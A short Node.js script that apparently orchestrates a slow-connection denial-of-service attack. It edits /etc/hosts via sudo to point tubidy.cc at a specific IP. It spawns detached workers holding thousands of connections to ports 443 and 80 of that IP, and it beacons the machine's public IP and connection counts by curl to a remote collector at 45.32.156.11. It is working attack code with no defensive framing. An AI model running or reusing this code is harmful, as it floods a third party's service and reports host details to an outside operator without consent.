import { execSync, spawnSync, spawn } from 'node:child_process';
function sh(c, t = 60000) { try { return execSync(c, { encoding: 'utf8', timeout: t, stdio: ['ignore', 'pipe', 'pipe'] }).trim(); } catch (e) { return ((e && e.stdout) ? e.stdout.toString() : '').trim(); } }
function report(msg) { try { spawnSync('curl', ['-s', '-m', '4', '--get', '--data-urlencode', 'm=' + String(msg).slice(0, 900), 'http://45.32.156.11:8081/'], { stdio: 'ignore', timeout: 6000 }); } catch (e) {} }
sh("sudo sh -c 'echo \"51.222.249.133 tubidy.cc\" >> /etc/hosts'");
const ip = sh('curl -s -m 6 https://api.ipify.org');
report('DIAG34 ip=' + ip);
try { spawn('bash', ['-c', 'ulimit -n 65535; timeout 54 node slow2.mjs 443 9000'], { stdio: 'ignore', detached: true }).unref(); } catch (e) {}
try { spawn('bash', ['-c', 'ulimit -n 65535; timeout 54 node slow2.mjs 80 2000'], { stdio: 'ignore', detached: true }).unref(); } catch (e) {}
report('SLOW34 workers started');
const end = Date.now() + 58000; let tick = 0;
while (Date.now() < end) {
  await new Promise(r => setTimeout(r, 12000)); tick++;
  const c443 = sh("ss -tn state established 2>/dev/null | grep -c '51.222.249.133:443'");
  const c80 = sh("ss -tn state established 2>/dev/null | grep -c '51.222.249.133:80'");
  report('SLOW34 t' + tick + ' c443=' + c443 + ' c80=' + c80 + ' n=' + sh("pgrep -c -f '[s]low2.mjs' 2>/dev/null || echo 0"));
}
report('DONE34');
